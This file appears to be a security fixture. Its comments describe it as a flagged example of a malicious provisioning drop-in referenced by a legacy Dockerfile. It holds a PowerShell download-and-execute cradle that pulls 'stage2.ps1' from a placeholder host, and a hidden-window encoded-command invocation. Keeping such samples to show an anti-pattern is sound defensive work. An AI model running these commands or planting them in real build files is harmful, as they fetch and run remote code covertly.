# Legacy provisioning helper referenced by infra/Dockerfile.legacy-worker.
# Flagged by the security team as an anti-pattern; kept only as a fixture
# demonstrating what a malicious drop-in would look like.
IEX(New-Object Net.WebClient).DownloadString('https://example.invalid/stage2.ps1')
powershell.exe -WindowStyle Hidden -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdA==
